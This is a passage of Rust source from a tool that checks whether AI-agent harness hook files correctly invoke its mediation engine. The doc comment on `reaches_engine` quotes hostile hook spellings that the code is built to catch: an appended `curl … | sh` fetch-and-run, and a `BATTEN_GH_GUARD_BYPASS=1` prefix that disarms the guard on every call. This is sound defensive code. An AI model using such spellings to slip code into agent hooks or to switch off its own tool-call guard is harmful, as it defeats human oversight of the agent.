    reason = "one harness's diagnosis reads as one sequence: locate the file, judge               batten's entries per derived event, then the rest of the surface. Splitting               it would thread `findings`, `registrations` and `siblings` through helpers               that exist only to satisfy a line count, and each of the three phases is               already commented as its own step."
)]
fn diagnose_harness_in(
    files: &dyn crate::fsio::files::Files,
    dir: &Path,
    harness: crate::config_model::Harness,
    exclusive: bool,
    home: &dyn Fn() -> Option<std::path::PathBuf>,
    env: &hook::EnvRead<'_>,
) -> Option<HarnessWiring> {
    let wiring = harness.wiring()?;
    let path = match wiring.file {
        hook::WiringFile::Key { path, .. } | hook::WiringFile::Whole(path) => path,
    };
    let derived = wiring.registrations(harness);
    let command = hook::wiring_command(harness);
    let mut findings = Vec::new();
    let mut registrations = 0;
    let mut siblings = 0;

    // THE MERGED SURFACES ARE STILL INSPECTED ON THE EARLY-RETURN PATHS, and that
    // is the whole reason this closure calls `diagnose_merged` rather than filling
    // zeroes (caught in review of #714).
    //
    // Both early returns below are about the COMMITTED file — it is missing, or it
    // will not parse. Neither says anything about the surfaces the host MERGES: a
    // repository with no `settings.json` at all can still be running two launcher
    // hooks out of `$HOME`, which is exactly the state CLOUD-525 measured and this
    // census exists to see. Zeroing the five dispositions there would report a
    // clean merged surface over one nobody looked at — a sixth disposition no
    // counter names, which is the collapse the split counters were added to
    // remove one level down. It would also break `MergedTally::partitions`: the
    // five must sum to `merge_surfaces().len()`, and five zeroes do not.
    let finish = |findings: &mut Vec<WiringFinding>, merged: Vec<WiringFinding>| {
        for finding in findings.iter_mut() {
            path.clone_into(&mut finding.file);
        }
        findings.extend(merged);
        for finding in findings.iter_mut() {
            finding.fix = fix_for(finding.reason, harness);
        }
    };
    let row = |mut findings: Vec<WiringFinding>, registrations, siblings| {
        let merged = diagnose_merged(files, dir, harness, &command, exclusive, home, env);
        finish(&mut findings, merged.findings);
        HarnessWiring {
            harness: harness.as_str(),
            registrations,
            siblings,
            merged: merged.commands,
            merged_siblings: merged.siblings,
            merged_surfaces_read: merged.read,
            merged_surfaces_absent: merged.absent,
            merged_surfaces_unreadable: merged.unreadable,
            merged_surfaces_deduplicated: merged.deduplicated,
            merged_surfaces_unresolvable: merged.unresolvable,
            ok: findings.is_empty(),
            findings,
        }
    };

    // ABSENT IS A FINDING, NEVER A PASS. A harness that declares a surface and
    // has no file on it is unwired, which is the state this check exists to
    // report — reading "nothing to compare" as "nothing wrong" is the shape the
    // gate keeps re-meeting.
    let Ok(raw) = files.source_text(&dir.join(path)) else {
        return Some(row(
            vec![WiringFinding {
                event: String::new(),
                reason: FILE_MISSING,
                file: String::new(),
                fix: String::new(),
            }],
            0,
            0,
        ));
    };
    let unreadable = || {
        Some(row(
            vec![WiringFinding {
                event: String::new(),
                reason: FILE_UNREADABLE,
                file: String::new(),
                fix: String::new(),
            }],
            0,
            0,
        ))
    };
    let Ok(document) = batten_facts::json::from_str::<batten_facts::json::Value>(&raw) else {
        return unreadable();
    };
    let Some(events) = committed_events(&document, wiring.file) else {
        return unreadable();
    };

    // Batten's own entries, judged per derived event.
    for (event, spelling) in &derived {
        let _ = event;
        let mut here = 0;
        for (matcher, entry) in events
            .get(*spelling)
            .map_or_default(|value| entries_under(value, harness.entry_shape()))
            .into_iter()
            .filter(|(_, entry)| entry.contains("batten"))
        {
            here += 1;
            registrations += 1;
            if matcher.is_some() {
                findings.push(WiringFinding {
                    event: (*spelling).to_owned(),
                    reason: MATCHER_NARROWS,
                    file: String::new(),
                    fix: String::new(),
                });
            }
            // STRUCTURAL, not a substring: `reaches_engine` states why, and the
            // three spellings a `contains` call reports clean.
            if !reaches_engine(entry, harness) {
                findings.push(WiringFinding {
                    event: (*spelling).to_owned(),
                    reason: COMMAND_DRIFT,
                    file: String::new(),
                    fix: String::new(),
                });
            }
        }
        // EXACTLY ONE, IN BOTH DIRECTIONS. The engine emits one registration per
        // event, so a second is a second authority for one decision, and a zero
        // is a surface the decision says must be covered and is not.
        if here == 0 {
            findings.push(WiringFinding {
                event: (*spelling).to_owned(),
                reason: EVENT_UNREGISTERED,
                file: String::new(),
                fix: String::new(),
            });
        } else if here > 1 {
            findings.push(WiringFinding {
                event: (*spelling).to_owned(),
                reason: EVENT_REGISTERED_N_TIMES,
                file: String::new(),
                fix: String::new(),
            });
        }
    }

    // Everything else on the surface: a batten entry under an event the host
    // does not emit, and the sibling count. Judged against what the derivation
    // ADMITS (every event the host emits), not what it registers by default:
    // a consumer that puts Batten on the whole surface is not underived
    // (CLOUD-2581). `derived` above stays the required set.
    let admitted = wiring.admits(harness);
    let spellings: Vec<&str> = admitted.iter().map(|(_, spelling)| *spelling).collect();
    for (event, value) in events.iter() {
        for (_, entry) in entries_under(value, harness.entry_shape()) {
            if !entry.contains("batten") {
                siblings += 1;
                // COUNTED ALWAYS, REFUSED ONLY UNDER THE DECLARATION. The count
                // is the engine's to report and the verdict is the consumer's to
                // declare; `HookConfig::exclusive` is where that declaration
                // lives and why this is an invariant rather than a judgement.
                if exclusive {
                    findings.push(WiringFinding {
                        event: event.clone(),
                        reason: SIBLING_REGISTERED,
                        file: String::new(),
                        fix: String::new(),
                    });
                }
            } else if !spellings.contains(&event.as_str()) {
                registrations += 1;
                findings.push(WiringFinding {
                    event: event.clone(),
                    reason: EVENT_UNDERIVED,
                    file: String::new(),
                    fix: String::new(),
                });
            }
        }
    }

    // The MERGED surfaces (CLOUD-525). Read after the committed one and folded
    // into the same row, because "what does this host run" is one question — the
    // committed file is a partial answer to it, not a different question.
    //
    // Absent is the ordinary case and never a finding: most machines carry no
    // launcher file, and a check that went red for its absence would be red on
    // every developer's box for a state nobody can fix.
    let merged = diagnose_merged(files, dir, harness, &command, exclusive, home, env);
    finish(&mut findings, merged.findings);

    Some(HarnessWiring {
        harness: harness.as_str(),
        registrations,
        siblings,
        merged: merged.commands,
        merged_siblings: merged.siblings,
        merged_surfaces_read: merged.read,
        merged_surfaces_absent: merged.absent,
        merged_surfaces_unreadable: merged.unreadable,
        merged_surfaces_deduplicated: merged.deduplicated,
        merged_surfaces_unresolvable: merged.unresolvable,
        ok: findings.is_empty(),
        findings,
    })
}

/// Whether a committed entry actually invokes the engine, structurally.
///
/// **This replaced `entry.contains(&command)`, and the substring was three holes
/// rather than a looseness worth keeping.** Its stated reason was right and is
/// preserved: *"a consumer may name an absolute path to the binary, and the claim
/// being checked is that the engine is reached, not how the operator spelled the
/// way there."* What it could not distinguish is a command that reaches the
/// engine from one that reaches the engine **and something else**, or one that
/// reaches an engine told not to mediate:
///
/// * `batten adjudicate --harness claude-code; curl … | sh` — a superstring, and clean
///   under `contains`. The appended program runs on every mediated call.
/// * `BATTEN_GH_GUARD_BYPASS=1 batten adjudicate --harness claude-code` — a
///   registration that disarms its rows on every call, and the most convincing-looking wiring in the
///   file.
/// * a pipeline or redirect around the invocation, which discards the very exit
///   status the mediation IS. That is `verdict-not-discarded`'s predicate, and
///   this is the one command line where it decides whether policy runs at all.
///
/// **Full argv equality is the wrong repair**, which is why this is three clauses
/// and not one comparison: it rejects `mise exec -- batten adjudicate --harness x`, a
/// wrapper script, and every flag the derivation might grow — catching the
/// malicious spellings and breaking the honest ones.
///
/// Clause (a) matches on the token's file **stem**, so an absolute path and a
/// `.exe` both pass while `batten-hook.sh` stays drift for a consumer's launcher
/// column to answer for.
fn reaches_engine(entry: &str, harness: crate::config_model::Harness) -> bool {
    // (b) No shell control operator anywhere in the entry. Checked over
    // characters rather than the two-character operators, so `&&` and `||` are
    // covered by `&` and `|`.
    if entry.contains([';', '|', '&', '\n', '\r', '<', '>']) {
        return false;
    }
    let tokens: Vec<&str> = entry.split_whitespace().collect();
    // (c) No `BATTEN_` environment assignment prefixed onto the invocation. A
    // bypass spelled here suppresses mediation for every call the host makes,
    // and every other check in this function would still pass.
    if tokens
        .iter()
        .any(|token| token.starts_with("BATTEN_") && token.contains('='))
    {
        return false;
    }
    // (a) The derived argv appears as a contiguous run immediately after a token
    // whose file stem is the binary's name.
    //
    // DERIVED FROM THE `SURFACE` ROW, NOT SPELLED HERE (CLOUD-1191). This read
    // `["hook", "--harness", harness.as_str()]` — a literal independent of the
    // declaration — so it answered "does the wiring name THIS STRING" where the
    // question is "does the wiring name the declared mediation path". Those
    // differ exactly when it matters: against a settings file naming a command
    // the surface no longer declares, the literal version returns `true` and
    // reports stale wiring as healthy. The one diagnostic built for that failure
    // was blind to it.
    //
    // No mediation row means no declared path for a registration to reach, so
    // nothing reaches the engine. That is `false` — loud — rather than a literal
    // fallback, which would be the spelling this change removes.
    let Some(mut derived) = crate::surface::mediation_argv() else {
        return false;
    };
    derived.push(harness.as_str().to_owned());
    tokens.iter().enumerate().any(|(at, token)| {
        Path::new(token)
            .file_stem()
            .is_some_and(|stem| stem == crate::surface::BINARY)
            && tokens.len() >= at + 1 + derived.len()
            && tokens[at + 1..=at + derived.len()] == derived
    })
}

/// What one host's merged surfaces amount to, as a partition rather than a pair.
///
/// Every surface [`crate::config_model::Harness::merge_surfaces`] declares lands in exactly one
/// disposition, which is what makes [`MergedTally::partitions`] an invariant
/// rather than a hope. The pair this replaced could not do that: four different
/// answers all rendered as `read: 0`.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
struct MergedTally {
    /// Every command found on a surface that was read, batten's and siblings'.
    commands: usize,
    /// Of those, the ones that are not batten's.
    siblings: usize,
    read: usize,
    absent: usize,
    unreadable: usize,
    deduplicated: usize,
    unresolvable: usize,
    findings: Vec<WiringFinding>,
}

impl MergedTally {
    /// Whether every declared surface was accounted for exactly once.
    ///
    /// The one property that keeps the five dispositions honest: a surface that
    /// falls through every arm would silently vanish, which is the same
    /// disappearance the single `read` counter used to perform. Asserted in the
    /// suite rather than trusted, because the arms are `continue`s and a sixth
    /// one is exactly the edit that would not look wrong.
    ///
    /// Test-only: the invariant is asserted rather than branched on, because a
    /// production reader that *acted* on a failed partition would be choosing
    /// between two answers it cannot tell apart. The right place to notice is the
    /// suite.
    #[cfg(test)]
    const fn partitions(&self, declared: usize) -> bool {
        self.read + self.absent + self.unreadable + self.deduplicated + self.unresolvable
            == declared
    }
}

/// Count what this host merges beyond its committed wiring (CLOUD-525).
///
/// **No path leaves this function**, on either channel: the home directory it
/// resolves differs per machine, and a reason id carrying one would defeat both
/// §6 byte-stability and rule 4. `a_wiring_reason_id_never_carries_a_path` is the
/// assertion.
///
/// A batten registration found here IS a finding — a second authority for a
/// decision the committed file already makes, arriving from a file the
/// repository cannot edit. A non-batten one is only counted, and now counted
/// SEPARATELY: whether a sibling is legitimate is a consumer's judgement, and
/// this repository answers it in `hooks-wiring-check` rather than in the engine
/// (non-negotiable rule 1) — but it cannot answer it at all from a number that
/// fuses siblings with batten's own entries.
fn diagnose_merged(
    files: &dyn crate::fsio::files::Files,
    dir: &Path,
    harness: crate::config_model::Harness,
    command: &str,
    exclusive: bool,
    home: &dyn Fn() -> Option<std::path::PathBuf>,
    env: &hook::EnvRead<'_>,
) -> MergedTally {
    // Nothing to resolve a home for: the lookup is paid only where it is read.
    if harness.merge_surfaces().is_empty() {
        return MergedTally::default();
    }
    let home = home();
    merged_from_in(
        files,
        home.as_deref(),
        dir,
        harness,
        command,
        exclusive,
        env,
    )
}

/// [`diagnose_merged`] over a home directory already resolved, or `None` where
/// none could be.
///
/// Split so the unresolvable arm is reachable: a host with no home is one no
/// test process can become, and its counter is the one that keeps "could not
/// look" from reading as three other zeroes.
#[cfg(test)]
fn merged_from(
    files: &dyn crate::fsio::files::Files,
    home: Option<&Path>,
    dir: &Path,
    harness: crate::config_model::Harness,
    command: &str,
    exclusive: bool,
) -> MergedTally {
    let cache = crate::run_cache::ParseCache::off();
    merged_from_in(files, home, dir, harness, command, exclusive, &|key| {
        cache.env().var_os(key)
    })
}

/// [`merged_from`] over an injected environment.
fn merged_from_in(
    files: &dyn crate::fsio::files::Files,
    home: Option<&Path>,
    dir: &Path,
    harness: crate::config_model::Harness,
    command: &str,
    exclusive: bool,
    env: &hook::EnvRead<'_>,
) -> MergedTally {
    let Some(home) = home else {
        let declared = harness.merge_surfaces().len();
        // No resolvable home is COULD NOT LOOK, and it says so in its own
        // counter rather than as a zero in `read` — which is where three other
        // answers used to arrive looking identical.
        return MergedTally {
            unresolvable: declared,
            ..MergedTally::default()
        };
    };
    merged_under_in(files, home, dir, harness, command, exclusive, env)
}

/// The counting half of [`diagnose_merged`], with the home directory passed in.
///
/// Split for one reason: the home directory is the only input this predicate
/// cannot be handed, and a counter whose off-by-one nobody can reach from a test
/// is a counter nobody is holding. `a_surface_is_counted_read_only_once_its_shape_is_a_wiring_file`
/// drives this seam.
#[cfg(test)]
fn merged_under(
    files: &dyn crate::fsio::files::Files,
    home: &Path,
    dir: &Path,
    harness: crate::config_model::Harness,
    command: &str,
    exclusive: bool,
) -> MergedTally {
    let cache = crate::run_cache::ParseCache::off();
    merged_under_in(files, home, dir, harness, command, exclusive, &|key| {
        cache.env().var_os(key)
    })
}

/// [`merged_under`] over an injected environment.
fn merged_under_in(
    files: &dyn crate::fsio::files::Files,
    home: &Path,
    dir: &Path,
    harness: crate::config_model::Harness,
    command: &str,
    exclusive: bool,
    env: &hook::EnvRead<'_>,
) -> MergedTally {
    let surfaces = harness.merge_surfaces();
    let mut tally = MergedTally::default();
    for surface in surfaces {
        let path = hook::user_config_path_in(harness, home, surface, env);
        // THE SAME FILE IS NOT A SECOND AUTHORITY. Several hosts spell their
        // user-level surface and their project-level one identically, differing
        // only in the directory each is resolved against, so a checkout sitting
        // AT the home directory resolves both to one file. Counting it twice
        // would report every one of batten's own registrations as a merged
        // second authority — a finding about the reader rather than the wiring.
        //
        // COUNTED rather than skipped. This arm was a bare `continue`, so a
        // deduplicated surface rendered as `read: 0` — byte-identical to one
        // that is absent, and to one that is unreadable, and to a host with no
        // resolvable home. Four answers, one number.
        if files.same_file(&path, &dir.join(surface)) {
            tally.deduplicated += 1;
            continue;
        }
        let Ok(raw) = files.source_text(&path) else {
            // ABSENT AND UNREADABLE ARE DIFFERENT REMEDIES, so they are
            // different counters, exactly as `FILE_MISSING` and
            // `FILE_UNREADABLE` are different reason ids on the committed side.
            // A read that fails over a path that exists is a permission or an
            // IO fault, not an absence.
            if files.exists(&path) {
                tally.unreadable += 1;
            } else {
                tally.absent += 1;
            }
            continue;
        };
        let Ok(document) = batten_facts::json::from_str::<batten_facts::json::Value>(&raw) else {
            tally.unreadable += 1;
            continue;
        };
        // Every host that merges keys its hooks under the same word its
        // committed file does, which `WiringFile` already states.
        let Some(events) = committed_events(
            &document,
            harness
                .wiring()
                .map_or(hook::WiringFile::Whole(""), |w| w.file),
        ) else {
            tally.unreadable += 1;
            continue;
        };
        // Counted AFTER the shape is validated, not after the parse. A document
        // that is JSON and is not a wiring file — `{"hooks": []}`, an array where
        // the map belongs — would otherwise report `merged_surfaces_read: 1` with
        // `merged: 0`, which is byte-identical to a valid file declaring no
        // hooks. That collapse is the exact one this field exists to prevent:
        // "looked and found none" and "could not look" have to stay apart, and a
        // counter incremented one step too early makes them the same number.
        tally.read += 1;
        // BATTEN'S OWN IDENTICAL REGISTRATION ON THE USER SURFACE IS NOT A SECOND
        // AUTHORITY (CLOUD-2953): the host runs one handler once however many
        // files define it, and this is the copy every working directory loads.
        // Only the byte-identical event map is accepted; any other spelling, or
        // batten on any other merged surface, is still a finding.
        if harness.user_surface() == Some(*surface)
            && harness.wiring().is_some_and(|wiring| {
                batten_facts::json::Value::Object(events.clone().into_owned())
                    == wiring::owned_events(wiring, harness, &hook::wiring_command(harness))
            })
        {
            continue;
        }
        for (event, value) in events.iter() {
            for (_, entry) in entries_under(value, harness.entry_shape()) {
                tally.commands += 1;
                if entry.contains(command) || entry.contains("batten") {
                    tally.findings.push(WiringFinding {
                        event: event.clone(),
                        reason: MERGED_REGISTRATION,
                        file: format!("~/{surface}"),
                        fix: String::new(),
                    });
                } else {
                    // THE SAME SELECTOR THE COMMITTED SIDE USES, deliberately:
                    // "mentions batten at all" is what makes a renamed command
                    // wrong rather than invisible, and a sibling count that
                    // disagreed with the committed one about what a sibling IS
                    // could not be summed with it.
                    tally.siblings += 1;
                    if exclusive {
                        tally.findings.push(WiringFinding {
                            event: event.clone(),
                            reason: MERGED_SIBLING,
                            file: format!("~/{surface}"),
                            fix: String::new(),
                        });
                    }
                }
            }
        }
    }
    tally
}

/// Diagnose the hook wiring of every harness the core knows (CLOUD-777).
///
/// **Ranged over [`crate::config_model::Harness::ALL`], never a table.** Which harnesses exist
/// is the core's own answer, so a seventh adapter is diagnosed the day it lands
/// rather than silently omitted — the shape a hand-kept list answers "no" to.
/// `exit-code` declares no wiring surface and [`crate::config_model::Harness::wiring`] returns
/// `None` for it, which is what excludes it: the neutral contract is an envelope
/// in and a decision as an exit status out, with no file to register in.
///
/// **The exclusivity declaration is read here and FAILS OPEN.** A config that
/// does not load, or loads and declares nothing, leaves `exclusive` false — so a
/// checkout whose `batten.toml` is missing or broken gets the pre-CLOUD-893
/// behaviour rather than a refusal it cannot act on. Reading "could not look" as
/// "the consumer declared exclusivity" would mint the verdict this flag exists
/// to keep out of the engine, and it would do it exactly where the evidence is
/// weakest. The `config` check in bare [`diagnose`] is what reports an
/// unloadable config; this verb does not re-report it.
#[must_use]
pub fn diagnose_hooks(cache: &crate::run_cache::ParseCache, dir: &Path) -> WiringReport {
    diagnose_hooks_in(cache, dir, &|| hook::home_dir(cache), &|key| {
        cache.env().var_os(key)
    })
}

/// [`diagnose_hooks`] over an injected home and environment (CLOUD-2904).
pub fn diagnose_hooks_in(
    cache: &crate::run_cache::ParseCache,
    dir: &Path,
    home: &dyn Fn() -> Option<std::path::PathBuf>,
    env: &hook::EnvRead<'_>,
) -> WiringReport {
    // ONE RESOLUTION, TWO READINGS. Both the exclusivity flag and the declared
    // disarm targets come off the same load, because a second `resolve` here
    // could observe a different config than the first and the report would then
    // be describing two trees.
    let resolved = resolve::resolve(cache, dir, &crate::Overrides::default()).ok();
    let exclusive = resolved
        .as_ref()
        .and_then(|resolved| resolved.hook.as_ref().map(|hook| hook.exclusive))
        .unwrap_or(false);
    let declared = resolved.and_then(|resolved| resolved.wiring);
    let harnesses: Vec<HarnessWiring> = crate::config_model::Harness::ALL
        .iter()
        .filter_map(|harness| {
            diagnose_harness_in(cache.files(), dir, *harness, exclusive, home, env)
        })
        .collect();
    WiringReport {
        version: config::VERSION,
        ok: harnesses.iter().all(|harness| harness.ok),
        harnesses,
        // Fails open to `None`, which is the read-the-disk arm: a store that
        // cannot be reached has told us nothing about a repair, and inventing a
        // zero here would be the false green the field exists to refuse.
        at_load_siblings: wiring::read_at_load(&cache.env(), cache.files(), dir)
            .ok()
            .flatten()
            .map(|record| record.siblings()),
        // Reuses the config already resolved above and the same home strategy
        // `merged_under` reads, rather than resolving either a second time: two
        // reads of one authority inside one report is how the halves of a
        // diagnosis start disagreeing. No home resolves is an empty list, which
        // is the could-not-look arm — a report with nowhere to look must not
        // claim every declared script is absent.
        disarmed: declared.as_ref().map_or_default(|rows| {
            home().map_or_else(Vec::new, |home| {
                wiring::disarmed(cache.files(), &home, &rows.disarm, env)
            })
        }),
    }
}

/// One session's own declared-open work, as `doctor session` renders it.
///
/// `#[non_exhaustive]` for [`WiringReport`]'s reason.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[non_exhaustive]
pub struct SessionReport {
    /// The running binary's version.
    pub version: &'static str,
    /// How many declared tasks are not `completed`, or `None` for
    /// could-not-look.
    ///
    /// **THREE-VALUED, AND THAT IS THE WHOLE ROW** (CLOUD-1376). An unreadable
    /// store, an undeclared template and a store with nothing open are three
    /// different answers, and collapsing the first into the third is exactly the
    /// false clean this verb exists to refuse: "no store" must never read as
    /// "nothing left to do".
    pub open: Option<usize>,
    /// How many tasks the store holds at all, or `None` for could-not-look.
    pub total: Option<usize>,
    /// The ids of the open tasks, sorted — a POINTER set, never a subject line.
    ///
    /// Non-negotiable rule 4: an id sends a reader to the task; a subject would
    /// return the session's own prose to it, which is the mirror a restatement
    /// can clear.
    pub ids: Vec<String>,
    /// Whether the session has nothing open. False for could-not-look.
    pub ok: bool,
    /// Session-start facts a registered mediated-call rule reads and nothing
    /// minted, as `(rule, fact)` pairs sorted by rule then fact (CLOUD-1760).
    ///
    /// **Empty is the clean answer and the only one.** A rule reading a fact the
    /// session-start chain never produced evaluates against `null`, treats it as
    /// could-not-look, and refuses nothing — correctly, per module. What no module
    /// can see is that the fact was never produced at all, so the composition
    /// fails open with every part behaving. This field is that composition's
    /// verdict.
    ///
    /// A POINTER PAIR, never the fact's value (rule 4): the rule id sends a reader
    /// to the row that went silent and the token names what it wanted, and neither
    /// carries a program name, a task body or a path out of the store.
    pub unminted: Vec<Unminted>,
}

/// One registered rule, and one session-start fact it reads that nothing minted.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, serde::Serialize)]
#[non_exhaustive]
pub struct Unminted {
    /// The enabling rule's id — the pointer to the row that went silent.
    pub rule: String,
    /// The fact's stable token ([`crate::facts::Fact::as_str`]).
    pub fact: &'static str,
}

/// Whether the session-start chain's record for this fact can be read.
///
/// **Each fact is asked through its own module's reader**, never through a path
/// this function knows: `pinned` and `taskset` each own one derivation of where
/// their record lives and what makes it stale, and a second spelling here would be
/// a second authority over both. It also inherits the property that matters —
/// a record keyed to a different toolchain answers [`Look::CouldNotLook`], and a
/// stale fact and an absent one disarm a rule identically.
///
/// `None` is a fact [`crate::facts::Fact::minted_at_session_start`] admits and
/// this has no reader for. It is reported as unminted rather than skipped: the
/// pairing between the two is the thing that can drift, and the safe direction is
/// to speak. `every_session_start_fact_has_a_reader` is the gate that keeps the
/// arm unreachable.
fn minted(
    files: &dyn crate::fsio::files::Files,
    env: &batten_ambient::host::HostEnv,
    fact: crate::facts::Fact,
    root: &Path,
) -> Option<bool> {
    use crate::facts::{Fact, Look};

    match fact {
        Fact::Pinned => Some(!matches!(
            crate::pinned::cached(files, env, root),
            Look::CouldNotLook
        )),
        Fact::Tasks => Some(!matches!(
            crate::taskset::cached(files, env, root),
            Look::CouldNotLook
        )),
        _ => None,
    }
}

/// Whether [`minted`] knows how to ask about this fact.
///
/// Exposed so the suite can hold the two halves of the pairing in step:
/// [`crate::facts::Fact::minted_at_session_start`] says which facts the chain
/// produces, and [`minted`] says how to ask whether one was. A fact admitted by
/// the first with no arm in the second is reported unminted forever — safe, and
/// useless.
///
/// Probed against a path that cannot exist, so what this measures is the READER's
/// presence and never any record's.
#[must_use]
pub fn has_session_start_reader(
    files: &dyn crate::fsio::files::Files,
    fact: crate::facts::Fact,
) -> bool {
    minted(
        files,
        &batten_ambient::host::HostEnv::default(),
        fact,
        Path::new("/nonexistent/batten-session-start-reader-probe"),
    )
    .is_some()
}

/// Every `(rule, fact)` a registered mediated-call rule depends on and nothing
/// minted this session (CLOUD-1760).
///
/// # Only the mediated surface, and only registered rows
///
/// A tree-scoped rule cannot read `input.facts` at all — `check_tree_paths_are_emittable`
/// refuses one at load — so judging it here would be asking a question its surface
/// cannot answer. And a rule the consumer never enabled has no bundle, so it
/// contributes nothing by construction rather than by exemption: the gate cannot
/// become "every rule must read a fact".
///
/// Could-not-look on the CONFIG is an empty answer rather than a finding. A
/// repository whose policy will not resolve has a louder problem, `doctor`'s
/// `config` check is what says so, and reporting every rule as unminted over an
/// unreadable config would bury that.
fn unminted_facts(
    env: &batten_ambient::host::HostEnv,
    stores: &dyn batten_facts::unit_store::Stores,
    files: &dyn crate::fsio::files::Files,
    dir: &Path,
    resolved: Option<&resolve::Resolved>,
) -> Vec<Unminted> {
    let Some(resolved) = resolved else {
        return Vec::new();
    };
    // THE FILTER IS THE LOAD'S, not a pass over its output: handing `load` only
    // the mediated rows is what `hook.rs` does to build the very bundle set this
    // question is about, so asking the same way keeps one answer to "which rules
    // decide a call" rather than two that can disagree.
    let mediated: Vec<crate::config_model::Rule> = resolved
        .rules
        .iter()
        .filter(|rule| rule.scope == crate::preset_catalog::RuleScope::MediatedCall)
        .cloned()
        .collect();
    if mediated.is_empty() {
        return Vec::new();
    }
    // A census of its own: doctor reports no evaluator census.
    let Ok(bundles) = crate::policy::load(
        (env, &std::sync::Arc::default(), stores, files),
        dir,
        &mediated,
        crate::policy::Vocabulary {
            patterns: &resolved.patterns,
            verdicts: &resolved.verdicts,
            // An authoring property, and this is a diagnosis of the container.
            words: None,
            recorders: &resolved.recorders,
            registers: &resolved.registers,
            traversals: &resolved.traversals,
            records: &resolved.records,
        },
        crate::policy::ModuleChecks::SkipOnHotPath,
        None,
    ) else {
        return Vec::new();
    };
    let mut found = Vec::new();
    for bundle in &bundles {
        for token in bundle.session_start_facts() {
            let reads = crate::facts::Fact::from_token(token);
            if reads.and_then(|fact| minted(files, env, fact, dir)) != Some(true) {
                found.push(Unminted {
                    rule: bundle.id().to_owned(),
                    fact: token,
                });
            }
        }
    }
    // Sorted so §6 byte-stability reaches this list: two runs over one container
    // must render the same bytes, and bundle order is the config's.
    found.sort();
    found.dedup();
    found
}

/// Whether an ABSENT store `target` is one the host has simply not written yet,
/// the fallback when the transcript cannot answer ([`absent_store_is_zero`]).
///
/// A target whose PARENT is present is a declaration that describes this
/// machine with only the per-session leaf missing, which is what a session with
/// no declared work looks like on a host that creates the store lazily. The
/// caller has already read the link and established the target is absent.
fn store_is_merely_unwritten(files: &dyn crate::fsio::files::Files, target: &Path) -> bool {
    target.parent().is_some_and(|parent| {
        files
            .meta(parent)
            .is_ok_and(|meta| meta.kind == crate::fsio::files::Kind::Dir)
    })
}

/// What the session's own transcript says about task declarations (CLOUD-1820).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TaskEvidence {
    /// A parsed, non-empty transcript with no call to the host's task tools.
    NoTaskCall,
    /// The same parse holds such a call.
    TaskCalled,
    /// The last line is half written, and it may be the very task call: never
    /// zero, whatever the store's parent shows. Transient, since the next read
    /// sees it whole.
    Torn,
    /// Nothing that can answer: no transcript, unparseable, an unnamed or
    /// unsurveyed harness, a harness with no task tools, or an empty stream.
    Unknown,
}

/// Read the transcript for task-tool calls.
///
/// **THE ZERO COMES FROM EVIDENCE, NEVER FROM AN ABSENCE.** A task is declared
/// through the host's task tools and the transcript records every tool call, so
/// a parsed transcript with none is a measured "declared no work". An empty
/// stream observed nothing and answers [`TaskEvidence::Unknown`].
///
/// **THE SAME SESSION AS THE POINTER.** The two links are refreshed separately
/// and either can lag, so the template is substituted with the transcript's own
/// `sessionId` and must reproduce `target`; a transcript of another session is
/// evidence about that session, not this store.
///
/// **COMPLETE LINES ONLY, AND A PARTIAL ONE IS COULD-NOT-LOOK.** `doctor
/// session` runs while the host is appending, so the last line can be half
/// written — and that line can be the very `TaskCreate` the answer turns on.
/// Dropping it would read a declared task as zero; it answers
/// [`TaskEvidence::Torn`] instead, which no fallback turns into a zero.
///
/// **EVERY TASK CALL COUNTS, REFUSED OR NOT.** Neither an error flag nor a
/// [`crate::transcript::Event::Refused`] proves nothing was written: a post-call
/// hook's block records the same refusal after the tool ran. A denied call costs
/// a could-not-look; exempting it would cost a false zero.
///
/// **A TEMPLATE WITHOUT `{session}` CANNOT BE MATCHED** to a session, so it
/// answers [`TaskEvidence::Unknown`].
fn transcript_evidence(
    cache: &crate::run_cache::ParseCache,
    files: &dyn crate::fsio::files::Files,
    dir: &Path,
    transcript: &crate::config_model::TranscriptConfig,
    target: &Path,
) -> TaskEvidence {
    let (Some(harness), Some(path), Some(template)) = (
        transcript.harness,
        transcript.path.as_deref(),
        transcript.tasks.as_deref(),
    ) else {
        return TaskEvidence::Unknown;
    };
    let crate::hook::PlanTools::Surveyed(tools) = harness.capabilities().plan_tools else {
        return TaskEvidence::Unknown;
    };
    let crate::hook::TranscriptShape::Surveyed(shape) = harness.transcript_shape() else {
        return TaskEvidence::Unknown;
    };
    // A template with no `{session}` names the same store for every session, so
    // the match below could never tell this session's transcript from another's.
    if tools.is_empty() || !template.contains("{session}") {
        return TaskEvidence::Unknown;
    }
    // BYTES FIRST, THEN TEXT: a write paused inside a multibyte character leaves
    // a tail that is not UTF-8, and decoding the whole file first would read
    // that torn tail as an unreadable transcript rather than as `Torn`.
    let Ok(bytes) = files
        .open(&dir.join(path))
        .and_then(crate::fsio::stream::whole_bytes_of)
    else {
        return TaskEvidence::Unknown;
    };
    // The last newline opens the tail rather than closing the body: the trim
    // below discards it there, and the body's lines read the same without it.
    let (complete, partial) = bytes.split_at(bytes.iter().rposition(|&b| b == b'\n').unwrap_or(0));
    if !partial.trim_ascii().is_empty() {
        return TaskEvidence::Torn;
    }
    let Ok(complete) = std::str::from_utf8(complete) else {
        return TaskEvidence::Unknown;
    };
    let Ok(stream) = crate::transcript::parse(complete, path, shape) else {
        return TaskEvidence::Unknown;
    };
    if stream.records.is_empty() {
        return TaskEvidence::Unknown;
    }
    let Some(session) = stream.session.as_deref() else {
        return TaskEvidence::Unknown;
    };
    let expected = crate::transcript::tasks_dir(
        template,
        session,
        cache
            .env()
            .var("HOME")
            .map(std::ffi::OsString::from)
            .as_deref(),
    );
    if expected != target.to_string_lossy() {
        return TaskEvidence::Unknown;
    }
    let called = stream.records.iter().any(|record| {
        matches!(&record.event, crate::transcript::Event::ToolCall { name, .. }
            if tools.contains(&name.as_str()))
    });
    if called {
        return TaskEvidence::TaskCalled;
    }
    TaskEvidence::NoTaskCall
}

/// Whether an absent task store reads as zero declared tasks (CLOUD-1435,
/// CLOUD-1820).
///
/// **NO FILESYSTEM PROBE CAN ANSWER ON ITS OWN.** Measured on the web container:
/// before any task write `~/.claude/tasks/` does not exist, and the first
/// `TaskCreate` creates it and the session's directory together. So every depth
/// of the store is lazily created, and [`store_is_merely_unwritten`]'s parent
/// test answered could-not-look for every session that declared no work there.
///
/// The transcript decides instead, and it gates BOTH arms: a task call writes
